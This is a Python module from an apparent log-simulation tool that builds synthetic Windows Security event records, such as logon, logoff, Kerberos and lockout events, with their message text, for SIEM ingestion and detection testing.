# modules/windows_events.py
# Simulates Windows Security Event Log entries in the WEC/WEF-rendered JSON
# shape produced by NXLog im_msvistalog / Winlogbeat / XDR Collector.
#
# Dataset (XSIAM):  microsoft_windows_raw
# XSIAM content pack reference:
#   https://cortex.marketplace.pan.dev/marketplace/details/MicrosoftWindowsEvents/
#   (demisto/content Packs/MicrosoftWindowsEvents – Security channel / Provider
#    "Microsoft-Windows-Security-Auditing")
# Transport:        http (XSIAM HTTP Log Collector)
#
# ── Scope (v1) ─────────────────────────────────────────────────────────────
# Only users in config.json whose primary device os_type == "Windows" are
# used.  macOS / Ubuntu / Android users are ignored by this module.  The
# user's Windows `hostname` and `ip` from the session_context is used as the
# event Computer and IpAddress respectively.
#
# ── Event IDs generated ────────────────────────────────────────────────────
# Endpoint (Security channel, Computer = user's workstation):
#   4624  An account was successfully logged on
#   4625  An account failed to log on
#   4634  An account was logged off
#   4647  User initiated logoff
#   4648  A logon was attempted using explicit credentials
#
# Synthetic Domain Controller (Security channel, Computer = "DC01.examplecorp.local"):
#   4740  A user account was locked out
#   4768  A Kerberos authentication ticket (TGT) was requested
#   4769  A Kerberos service ticket was requested
#   4771  Kerberos pre-authentication failed
#   4776  The computer attempted to validate the credentials for an account
#
# ── State awareness ────────────────────────────────────────────────────────
# The module keeps in-memory state per user for the life of the process:
#   • open logon sessions (logon_id → workstation, ip, logon_type, start_time)
#   • password-failure streaks (for lockout pacing)
# Logoff events (4634 / 4647) are ONLY emitted for a TargetLogonId that was
# produced by a prior 4624 in this same process.  Logoff time is always
# minutes-to-hours after the corresponding logon.  Workstation logons are
# paired with a DC 4768 (domain) or 4776 (NTLM) a fraction of a second
# earlier so the cross-host correlation line up in XSIAM UEBA.
#
# ── JSON shape ─────────────────────────────────────────────────────────────
# Every event is a single JSON object whose top-level fields mirror the
# NXLog im_msvistalog flat layout that the XSIAM content pack parses.  The
# EventData fields are merged into the top level (this is what NXLog emits
# by default and what the demisto Security parser expects).  The same
# payload is also repeated inside a nested "EventData" object so modeling
# rules that look at either shape find their fields.
#
# This module only generates synthetic events for log-ingestion and
# detection-rule testing. It never touches a real Windows machine.

import os
import random
import re
import time
import json
import uuid
import base64
import hashlib
import threading
import collections
import functools
import heapq
import itertools
import queue as _queue_mod
from datetime import datetime, timezone, timedelta
from xml.sax.saxutils import escape as _xml_escape

try:
    from lxml import etree as _etree
    _HAS_LXML = True
except ImportError:
    _HAS_LXML = False

try:
    from modules.session_utils import xfeed_take as _xfeed_take
except ImportError:  # pragma: no cover - script-style import
    from session_utils import xfeed_take as _xfeed_take

try:
    from modules.session_utils import (get_random_user, get_user_by_name, get_random_anon_ip_ctx,
                                        publish_activity, pick_active_session, CORRELATE_PROB,
                                        carry_focus as _carry_focus, focus_user as _focus_user,
                                        is_onboarded as _is_onboarded, is_new_hire as _is_new_hire,
                                        site_dc as _site_dc, user_rid as _user_rid,
                                        rotation_enabled as _rotation_enabled,
                                        rotation_pool as _rotation_pool,
                                        novelty_for as _novelty_for,
                                        novelty_host_prob as _novelty_host_prob)
except ImportError:
    from session_utils import (get_random_user, get_user_by_name, get_random_anon_ip_ctx,
                               publish_activity, pick_active_session, CORRELATE_PROB,
                               carry_focus as _carry_focus, focus_user as _focus_user,
                               is_onboarded as _is_onboarded, is_new_hire as _is_new_hire,
                               site_dc as _site_dc, user_rid as _user_rid,
                               rotation_enabled as _rotation_enabled,
                               rotation_pool as _rotation_pool,
                               novelty_for as _novelty_for,
                               novelty_host_prob as _novelty_host_prob)


def _publish_logon(u):
    """Publish a Windows logon as an active session (session start) for cross-plane correlation.

    Inside a worker thread the logon is not out yet: _schedule() moves the result to
    start at now, so its 4624 is stamped up to a few seconds AFTER it was built. A
    publish at build time let a firewall/proxy/DNS consumer emit for the user BEFORE
    their logon (17% of correlated picks, 2-4 s early, measured 2026-10-21). Workers
    therefore hand the publish to _schedule(), which releases it with the result's last
    event; everything else (scenarios, direct calls) publishes immediately."""
    if not u:
        return
    if _deferring():
        pending = getattr(_DEFER_IDS, "publish", None)
        if pending is None:
            pending = _DEFER_IDS.publish = []
        pending.append(u)
        return
    _publish_now(u)


def _publish_now(u, ts=None):
    publish_activity(u.get("username"), private_ip=u.get("ip"), hostname=u.get("hostname"),
                     department=u.get("department"), email=u.get("email"),
                     display_name=u.get("display_name"), ts=ts)


def _pick_windows_user_corr(session_context):
    """Follow-on Windows picker: prefer a currently-active Windows user (correlates to a recent
    logon), else a random Windows user."""
    if session_context and pick_active_session and random.random() < CORRELATE_PROB:
        s = pick_active_session()
        if s:
            wins = _get_windows_users(session_context)
            for w in wins:
                if w.get("username") == s["username"]:
                    return w
    return _pick_windows_user(session_context)


# Required module-level attributes (the auto-loader uses these)

NAME        = "Windows Event Log"
DESCRIPTION = "Simulates Windows Security channel events (4624/4625/4634/4647/4648/4740/4768/4769/4771/4776) in NXLog-style JSON."
XSIAM_VENDOR  = "Microsoft"
XSIAM_PRODUCT = "Windows"
CONFIG_KEY    = "windows_events_config"
NATIVE_TRANSPORT = "wec"
SOURCE_IDENTIFIER = "63b0fbeb501e4650896e7064d3412e14"   # Cribl "Windows Event Logs" -> microsoft_windows_raw
INTEGRATION_IDENTIFIER = "logsim:windows_events"
# generate_log() only DRAINS what the per-host workers buffered; the dashboard rate sets
# Windows VOLUME through set_event_interval() below, not through how often it calls.
# Draining faster than this adds nothing, and at the dashboard's 10,000 calls/s the drain
# loop (each call walks the whole roster in _get_windows_users) held the GIL so the
# workers and the releaser starved: 0 events in 30 s (measured 2026-10-21). The dashboard
# polls no faster than this floor.
MIN_EVENT_INTERVAL = 0.05

# Module-level pacing state
last_threat_event_time = 0

# Set from config at generate_log() time so _build_event can use it
_BUILD_EVENT_OS_SUBTYPE = "Windows 10"


# Static Windows reference data

_PROVIDER_NAME = "Microsoft-Windows-Security-Auditing"
_PROVIDER_GUID = "{54849625-5478-4994-a5ba-3e3b0328c30d}"
_CHANNEL       = "Security"

# Logon types per Microsoft docs for event 4624
# https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4624
_LOGON_TYPE_LABELS = {
    2:  "Interactive",
    3:  "Network",
    4:  "Batch",
    5:  "Service",
    7:  "Unlock",
    8:  "NetworkCleartext",
    9:  "NewCredentials",
    10: "RemoteInteractive",
    11: "CachedInteractive",
    12: "CachedRemoteInteractive",
    13: "CachedUnlock",
}

# Keywords bitmask values Windows emits in the record header.
# 0x8020000000000000 = Audit Success
# 0x8010000000000000 = Audit Failure
_KW_AUDIT_SUCCESS = "0x8020000000000000"
_KW_AUDIT_FAILURE = "0x8010000000000000"

# (EventID → (Task category number, Task name, Version, default-success-or-failure))
# Task numbers pulled from the Security provider manifest on Windows 10/11.
_EVENT_META = {
    4624: {"task": 12544, "category": "Logon",                 "version": 2, "outcome": "success"},
    4625: {"task": 12546, "category": "Logon",                 "version": 0, "outcome": "failure"},
    4634: {"task": 12545, "category": "Logoff",                "version": 0, "outcome": "success"},
    4647: {"task": 12545, "category": "Logoff",                "version": 0, "outcome": "success"},
    4648: {"task": 12544, "category": "Logon",                 "version": 0, "outcome": "success"},
    4740: {"task": 13824, "category": "User Account Management","version": 0, "outcome": "success"},
    4768: {"task": 14339, "category": "Kerberos Authentication Service", "version": 2, "outcome": "success"},
    4769: {"task": 14337, "category": "Kerberos Service Ticket Operations", "version": 2, "outcome": "success"},
    4771: {"task": 14339, "category": "Kerberos Authentication Service", "version": 0, "outcome": "failure"},
    4776: {"task": 14336, "category": "Credential Validation", "version": 0, "outcome": "success"},
    4672: {"task": 12548, "category": "Special Logon",          "version": 0, "outcome": "success"},
    4688: {"task": 13312, "category": "Process Creation",       "version": 2, "outcome": "success"},
    4689: {"task": 13313, "category": "Process Termination",    "version": 0, "outcome": "success"},
    4767: {"task": 13824, "category": "User Account Management","version": 0, "outcome": "success"},
    4662: {"task": 14080, "category": "Directory Service Access","version": 0, "outcome": "success"},
    4656: {"task": 12800, "category": "File System",            "version": 1, "outcome": "success"},
    4663: {"task": 12800, "category": "File System",            "version": 1, "outcome": "success"},
    4741: {"task": 13825, "category": "Computer Account Management","version": 0, "outcome": "success"},
    4742: {"task": 13825, "category": "Computer Account Management","version": 0, "outcome": "success"},
    4781: {"task": 13824, "category": "User Account Management",   "version": 0, "outcome": "success"},
    4728: {"task": 13826, "category": "Security Group Management",   "version": 0, "outcome": "success"},
    4732: {"task": 13826, "category": "Security Group Management",   "version": 0, "outcome": "success"},
    4756: {"task": 13826, "category": "Security Group Management",   "version": 0, "outcome": "success"},
    4729: {"task": 13826, "category": "Security Group Management",   "version": 0, "outcome": "success"},
    4733: {"task": 13826, "category": "Security Group Management",   "version": 0, "outcome": "success"},
    4757: {"task": 13826, "category": "Security Group Management",   "version": 0, "outcome": "success"},
    5136: {"task": 14081, "category": "Directory Service Changes",  "version": 0, "outcome": "success"},
    5137: {"task": 14081, "category": "Directory Service Changes",  "version": 0, "outcome": "success"},
    # AD CS audit records come from the Security-Auditing provider, not from
    # Microsoft-Windows-CertificationAuthority: captured 2026-11-20 from DC1.lab.local
    # shows Provider Name='Microsoft-Windows-Security-Auditing', Task=12805
    # ("Certification Services") and Keywords=0x8020000000000000.
    # Versions: 4886/4887 are Version 1, 4898 is Version 0 (all three captured on the
    # same host). 4888/4899/4900 have never been observed here, so their version
    # follows the nearest captured sibling and is not independently verified.
    4886: {"task": 12805, "category": "Certification Services",    "version": 1, "outcome": "success"},
    4887: {"task": 12805, "category": "Certification Services",    "version": 1, "outcome": "success"},
    4888: {"task": 12805, "category": "Certification Services",    "version": 1, "outcome": "failure"},
    4898: {"task": 12805, "category": "Certification Services",    "version": 0, "outcome": "success"},
    4899: {"task": 12805, "category": "Certification Services",    "version": 0, "outcome": "success"},
    4900: {"task": 12805, "category": "Certification Services",    "version": 0, "outcome": "success"},
    4720: {"task": 13824, "category": "User Account Management",   "version": 0, "outcome": "success"},
    4722: {"task": 13824, "category": "User Account Management",   "version": 0, "outcome": "success"},
    4724: {"task": 13824, "category": "User Account Management",   "version": 0, "outcome": "success"},
    4725: {"task": 13824, "category": "User Account Management",   "version": 0, "outcome": "success"},
    4726: {"task": 13824, "category": "User Account Management",   "version": 0, "outcome": "success"},
    4738: {"task": 13824, "category": "User Account Management",   "version": 0, "outcome": "success"},
    4697: {"task": 12805, "category": "Security System Extension",  "version": 0, "outcome": "success"},
    1102: {"task": 104,   "category": "Log clear",                  "version": 0, "outcome": "success"},
    # Forest/domain trust + SID-history (Phase 2 rogue-forest-trust chain)
    4706: {"task": 13568, "category": "Authentication Policy Change", "version": 0, "outcome": "success"},
    4707: {"task": 13568, "category": "Authentication Policy Change", "version": 0, "outcome": "success"},
    4716: {"task": 13568, "category": "Authentication Policy Change", "version": 0, "outcome": "success"},
    4865: {"task": 13568, "category": "Authentication Policy Change", "version": 0, "outcome": "success"},
    4866: {"task": 13568, "category": "Authentication Policy Change", "version": 0, "outcome": "success"},
    4867: {"task": 13568, "category": "Authentication Policy Change", "version": 0, "outcome": "success"},
    4765: {"task": 13824, "category": "User Account Management",     "version": 0, "outcome": "success"},
    4766: {"task": 13824, "category": "User Account Management",     "version": 0, "outcome": "failure"},
    # DCShadow — detailed directory-service replication (rogue DC pushing changes)
    4928: {"task": 14083, "category": "Detailed Directory Service Replication", "version": 0, "outcome": "success"},
    4929: {"task": 14083, "category": "Detailed Directory Service Replication", "version": 0, "outcome": "success"},
    4698: {"task": 12804, "category": "Other Object Access Events", "version": 1, "outcome": "success"},
    4699: {"task": 12804, "category": "Other Object Access Events", "version": 1, "outcome": "success"},
    5140: {"task": 12808, "category": "File Share",                 "version": 1, "outcome": "success"},
    5145: {"task": 12811, "category": "Detailed File Share",        "version": 0, "outcome": "success"},
    # Directory Service (LDAP interface) diagnostics. Not a Security-channel audit
    # event: the provider, channel and keyword differ, so they are carried here
    # rather than at the _build_event call sites. Provider GUID and channel are the
    # values the tenant's own agent-collected 1644 events report; the task value
    # (LDAP Interface) is documented but is not stored by the tenant's parser and is
    # not read by any detector.
    1644: {"task": 1408, "category": "LDAP Interface", "version": 0, "outcome": "success",
           "provider_name": "Microsoft-Windows-ActiveDirectory_DomainService",
           "provider_guid": "{0E8478C5-3605-4E8C-8497-1E730C959516}",
           "channel": "Directory Service",
           "keywords": "0x8000000000000000",
           # Rendered as a classic Directory Service event, not a Security audit:
           # RenderingInfo names the DS provider and the keyword bit 0x80.. is "Classic".
           "rendering_provider": "Microsoft-Windows-ActiveDirectory_DomainService",
           "rendering_keyword": "Classic"},
}

def _format_message(event_id: int, ed: dict) -> str:
    """Build the full Windows-style message text for a given event ID."""
    d = ed
    _b = _MSG_BUILDERS.get(event_id)
    if _b:
        return _b(d)
    return f"Event ID {event_id}"


def _msg_4624(d):
    return (
        "An account was successfully logged on.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Logon Information:\r\n"
        f"\tLogon Type:\t\t{d.get('LogonType','')}\r\n"
        f"\tRestricted Admin Mode:\t{d.get('RestrictedAdminMode','-')}\r\n"
        f"\tVirtual Account:\t\t{d.get('VirtualAccount','')}\r\n"
        f"\tElevated Token:\t\t{d.get('ElevatedToken','')}\r\n\r\n"
        f"Impersonation Level:\t\t{d.get('ImpersonationLevel','')}\r\n\r\n"
        "New Logon:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('TargetLogonId','')}\r\n"
        f"\tLinked Logon ID:\t\t{d.get('TargetLinkedLogonId','0x0')}\r\n"
        f"\tNetwork Account Name:\t{d.get('TargetOutboundUserName','-')}\r\n"
        f"\tNetwork Account Domain:\t{d.get('TargetOutboundDomainName','-')}\r\n"
        f"\tLogon GUID:\t\t{d.get('LogonGuid','')}\r\n\r\n"
        "Process Information:\r\n"
        f"\tProcess ID:\t\t{d.get('ProcessId','')}\r\n"
        f"\tProcess Name:\t\t{d.get('ProcessName','')}\r\n\r\n"
        "Network Information:\r\n"
        f"\tWorkstation Name:\t{d.get('WorkstationName','')}\r\n"
        f"\tSource Network Address:\t{d.get('IpAddress','')}\r\n"
        f"\tSource Port:\t\t{d.get('IpPort','')}\r\n\r\n"
        "Detailed Authentication Information:\r\n"
        f"\tLogon Process:\t\t{d.get('LogonProcessName','')}\r\n"
        f"\tAuthentication Package:\t{d.get('AuthenticationPackageName','')}\r\n"
        f"\tTransited Services:\t{d.get('TransmittedServices','')}\r\n"
        f"\tPackage Name (NTLM only):\t{d.get('LmPackageName','')}\r\n"
        f"\tKey Length:\t\t{d.get('KeyLength','')}\r\n\r\n"
        "This event is generated when a logon session is created. It is generated on "
        "the computer that was accessed.\r\n\r\n"
        "The subject fields indicate the account on the local system which requested "
        "the logon. This is most commonly a service such as the Server service, or a "
        "local process such as Winlogon.exe or Services.exe.\r\n\r\n"
        "The logon type field indicates the kind of logon that occurred. The most common "
        "types are 2 (interactive) and 3 (network).\r\n\r\n"
        "The New Logon fields indicate the account for whom the new logon was created, "
        "i.e. the account that was logged on.\r\n\r\n"
        "The network fields indicate where a remote logon request originated. Workstation "
        "name is not always available and may be left blank in some cases.\r\n\r\n"
        "The impersonation level field indicates the extent to which a process in the "
        "logon session can impersonate.\r\n\r\n"
        "The authentication information fields provide detailed information about this "
        "specific logon request.\r\n"
        "\t- Logon GUID is a unique identifier that can be used to correlate this event "
        "with a KDC event.\r\n"
        "\t- Transited services indicate which intermediate services have participated in "
        "this logon request.\r\n"
        "\t- Package name indicates which sub-protocol was used among the NTLM protocols.\r\n"
        "\t- Key length indicates the length of the generated session key. This will be 0 "
        "if no session key was requested."
    )


def _msg_4625(d):
    return (
        "An account failed to log on.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Logon Type:\t\t\t{}\r\n\r\n".format(d.get('LogonType','')) +
        "Account For Which Logon Failed:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}\r\n\r\n"
        "Failure Information:\r\n"
        f"\tFailure Reason:\t\t{d.get('FailureReason','')}\r\n"
        f"\tStatus:\t\t\t{d.get('Status','')}\r\n"
        f"\tSub Status:\t\t{d.get('SubStatus','')}\r\n\r\n"
        "Process Information:\r\n"
        f"\tCaller Process ID:\t{d.get('ProcessId','')}\r\n"
        f"\tCaller Process Name:\t{d.get('ProcessName','')}\r\n\r\n"
        "Network Information:\r\n"
        f"\tWorkstation Name:\t{d.get('WorkstationName','')}\r\n"
        f"\tSource Network Address:\t{d.get('IpAddress','')}\r\n"
        f"\tSource Port:\t\t{d.get('IpPort','')}\r\n\r\n"
        "Detailed Authentication Information:\r\n"
        f"\tLogon Process:\t\t{d.get('LogonProcessName','')}\r\n"
        f"\tAuthentication Package:\t{d.get('AuthenticationPackageName','')}\r\n"
        f"\tTransited Services:\t{d.get('TransmittedServices','')}\r\n"
        f"\tPackage Name (NTLM only):\t{d.get('LmPackageName','')}\r\n"
        f"\tKey Length:\t\t{d.get('KeyLength','')}\r\n\r\n"
        "The subject fields indicate the account on the local system which requested "
        "the logon. This is most commonly a service such as the Server service, or a "
        "local process such as Winlogon.exe or Services.exe.\r\n\r\n"
        "The Logon Type field indicates the kind of logon that was requested. The most "
        "common types are 2 (interactive) and 3 (network).\r\n\r\n"
        "The Process Information fields indicate which account and process on the system "
        "requested the logon.\r\n\r\n"
        "The Network Information fields indicate where a remote logon request originated. "
        "Workstation name is not always available and may be left blank in some cases.\r\n\r\n"
        "The authentication information fields provide detailed information about this "
        "specific logon request.\r\n"
        "\t- Transited services indicate which intermediate services have participated in "
        "this logon request.\r\n"
        "\t- Package name indicates which sub-protocol was used among the NTLM protocols.\r\n"
        "\t- Key length indicates the length of the generated session key. This will be 0 "
        "if no session key was requested."
    )


def _msg_4634(d):
    return (
        "An account was logged off.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('TargetLogonId','')}\r\n\r\n"
        f"Logon Type:\t\t\t{d.get('LogonType','')}\r\n\r\n"
        "This event is generated when a logon session is destroyed. It may be positively "
        "correlated with a logon event using the Logon ID value. Logon IDs are only unique "
        "between reboots on the same computer."
    )


def _msg_4647(d):
    return (
        "User initiated logoff:\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('TargetLogonId','')}"
    )


def _msg_4648(d):
    return (
        "A logon was attempted using explicit credentials.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n"
        f"\tLogon GUID:\t\t{d.get('LogonGuid','')}\r\n\r\n"
        "Account Whose Credentials Were Used:\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}\r\n"
        f"\tLogon GUID:\t\t{d.get('TargetLogonGuid','')}\r\n\r\n"
        "Target Server:\r\n"
        f"\tTarget Server Name:\t{d.get('TargetServerName','')}\r\n"
        f"\tAdditional Information:\t{d.get('TargetInfo','')}\r\n\r\n"
        "Process Information:\r\n"
        f"\tProcess ID:\t\t{d.get('ProcessId','')}\r\n"
        f"\tProcess Name:\t\t{d.get('ProcessName','')}\r\n\r\n"
        "Network Information:\r\n"
        f"\tNetwork Address:\t{d.get('IpAddress','')}\r\n"
        f"\tPort:\t\t\t{d.get('IpPort','')}\r\n\r\n"
        "This event is generated when a process attempts to log on an account by "
        "explicitly specifying that account's credentials.  This most commonly occurs "
        "in batch-type configurations such as scheduled tasks, or when using the "
        "RUNAS command."
    )


def _msg_4740(d):
    return (
        "A user account was locked out.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Account That Was Locked Out:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tCaller Computer Name:\t{d.get('TargetDomainName','')}"
    )


def _msg_4768(d):
    domain_dns = d.get('TargetDomainName', '')
    domain_nb = domain_dns.split('.')[0].upper() if '.' in domain_dns else domain_dns
    acct = d.get('TargetUserName', '').split('@')[0]
    user_id = f"{domain_nb}\\{acct}" if domain_nb else d.get('TargetSid', '')
    svc_name = d.get('ServiceName', '')
    svc_id = f"{domain_nb}\\{svc_name}" if domain_nb else d.get('ServiceSid', '')
    return (
        "A Kerberos authentication ticket (TGT) was requested.\r\n\r\n"
        "Account Information:\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tSupplied Realm Name:\t{domain_dns}\r\n"
        f"\tUser ID:\t\t\t{user_id}\r\n\r\n"
        "Service Information:\r\n"
        f"\tService Name:\t\t{svc_name}\r\n"
        f"\tService ID:\t\t{svc_id}\r\n\r\n"
        "Network Information:\r\n"
        f"\tClient Address:\t\t{d.get('IpAddress','')}\r\n"
        f"\tClient Port:\t\t{d.get('IpPort','')}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tTicket Options:\t\t{d.get('TicketOptions','')}\r\n"
        f"\tResult Code:\t\t{d.get('Status','')}\r\n"
        f"\tTicket Encryption Type:\t{d.get('TicketEncryptionType','')}\r\n"
        f"\tPre-Authentication Type:\t{d.get('PreAuthType','')}\r\n\r\n"
        "Certificate Information:\r\n"
        f"\tCertificate Issuer Name:\t\t{d.get('CertIssuerName','')}\r\n"
        f"\tCertificate Serial Number:\t{d.get('CertSerialNumber','')}\r\n"
        f"\tCertificate Thumbprint:\t\t{d.get('CertThumbprint','')}\r\n\r\n"
        "Certificate information is only provided if a certificate was used for "
        "pre-authentication.\r\n\r\n"
        "Pre-authentication types, ticket options, encryption types and result codes "
        "are defined in RFC 4120."
    )


def _msg_4769(d):
    return (
        "A Kerberos service ticket was requested.\r\n\r\n"
        "Account Information:\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}\r\n"
        f"\tLogon GUID:\t\t{d.get('LogonGuid','')}\r\n\r\n"
        "Service Information:\r\n"
        f"\tService Name:\t\t{d.get('ServiceName','')}\r\n"
        f"\tService ID:\t\t{d.get('ServiceSid','')}\r\n\r\n"
        "Network Information:\r\n"
        f"\tClient Address:\t\t{d.get('IpAddress','')}\r\n"
        f"\tClient Port:\t\t{d.get('IpPort','')}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tTicket Options:\t\t{d.get('TicketOptions','')}\r\n"
        f"\tTicket Encryption Type:\t{d.get('TicketEncryptionType','')}\r\n"
        f"\tFailure Code:\t\t{d.get('Status','')}\r\n"
        f"\tTransited Services:\t{d.get('TransmittedServices','')}\r\n\r\n"
        "This event is generated every time access is requested to a resource such as a "
        "computer or a Windows service.  The service name indicates the resource to which "
        "access was requested.\r\n\r\n"
        "This event can be correlated with Windows logon events by comparing the Logon GUID "
        "fields in each event.  The logon event occurs on the machine that was accessed, "
        "which is often a different machine than the domain controller which issued the "
        "service ticket.\r\n\r\n"
        "Ticket options, encryption types, and failure codes are defined in RFC 4120."
    )


def _msg_4771(d):
    return (
        "Kerberos pre-authentication failed.\r\n\r\n"
        "Account Information:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n\r\n"
        "Service Information:\r\n"
        f"\tService Name:\t\t{d.get('ServiceName','')}\r\n\r\n"
        "Network Information:\r\n"
        f"\tClient Address:\t\t{d.get('IpAddress','')}\r\n"
        f"\tClient Port:\t\t{d.get('IpPort','')}\r\n\r\n"
        "Additional Information:\r\n"
        f"\tTicket Options:\t\t{d.get('TicketOptions','')}\r\n"
        f"\tFailure Code:\t\t{d.get('Status','')}\r\n"
        f"\tPre-Authentication Type:\t{d.get('PreAuthType','')}\r\n\r\n"
        "Certificate Information:\r\n"
        f"\tCertificate Issuer Name:\t\t{d.get('CertIssuerName','')}\r\n"
        f"\tCertificate Serial Number:\t{d.get('CertSerialNumber','')}\r\n"
        f"\tCertificate Thumbprint:\t\t{d.get('CertThumbprint','')}"
    )


def _msg_4776(d):
    return (
        "The computer attempted to validate the credentials for an account.\r\n\r\n"
        f"Authentication Package:\t{d.get('PackageName','MICROSOFT_AUTHENTICATION_PACKAGE_V1_0')}\r\n"
        f"Logon Account:\t\t{d.get('TargetUserName','')}\r\n"
        f"Source Workstation:\t{d.get('Workstation','')}\r\n"
        f"Error Code:\t\t{d.get('Status','')}"
    )


def _msg_4672(d):
    raw = d.get('PrivilegeList', '')
    privs_fmt = "\r\n\t\t\t".join(raw.split()) if raw else raw
    return (
        "Special privileges assigned to new logon.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        f"Privileges:\t\t{privs_fmt}"
    )


def _msg_4688(d):
    return (
        "A new process has been created.\r\n\r\n"
        "Creator Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Target Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('TargetLogonId','')}\r\n\r\n"
        "Process Information:\r\n"
        f"\tNew Process ID:\t\t{d.get('NewProcessId','')}\r\n"
        f"\tNew Process Name:\t{d.get('NewProcessName','')}\r\n"
        f"\tToken Elevation Type:\t{d.get('TokenElevationType','')}\r\n"
        f"\tMandatory Label:\t\t{d.get('MandatoryLabel','')}\r\n"
        f"\tCreator Process ID:\t{d.get('ProcessId','')}\r\n"
        f"\tCreator Process Name:\t{d.get('ParentProcessName','')}\r\n"
        f"\tProcess Command Line:\t{d.get('CommandLine','')}"
    )


def _msg_4689(d):
    return (
        "A process has exited.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Process Information:\r\n"
        f"\tProcess ID:\t{d.get('ProcessId','')}\r\n"
        f"\tProcess Name:\t{d.get('ProcessName','')}\r\n"
        f"\tExit Status:\t{d.get('Status','0x0')}"
    )


def _msg_4767(d):
    return (
        "A user account was unlocked.\r\n\r\n"
        "Subject:\r\n"
        f"\tSecurity ID:\t\t{d.get('SubjectUserSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('SubjectUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('SubjectDomainName','')}\r\n"
        f"\tLogon ID:\t\t{d.get('SubjectLogonId','')}\r\n\r\n"
        "Target Account:\r\n"
        f"\tSecurity ID:\t\t{d.get('TargetSid','')}\r\n"
        f"\tAccount Name:\t\t{d.get('TargetUserName','')}\r\n"
        f"\tAccount Domain:\t\t{d.get('TargetDomainName','')}"
    )


# Access mask -> "Accesses:" display name. Values per the Active Directory Access Codes
# and Rights table in the Microsoft reference for event 4662.
_ACCESS_MASK_TO_NAME = {
    "0x1":     "Create Child",
    "0x2":     "Delete Child",
    "0x4":     "List Contents",
    "0x8":     "Write Self",
    "0x10":    "Read Property",
    "0x20":    "Write Property",
    "0x40":    "Delete Tree",
    "0x80":    "List Object",
    "0x100":   "Control Access",
    "0x10000": "DELETE",
    "0x20000": "READ_CONTROL",
    "0x40000": "WRITE_DAC",
    "0x80000": "WRITE_OWNER",
}


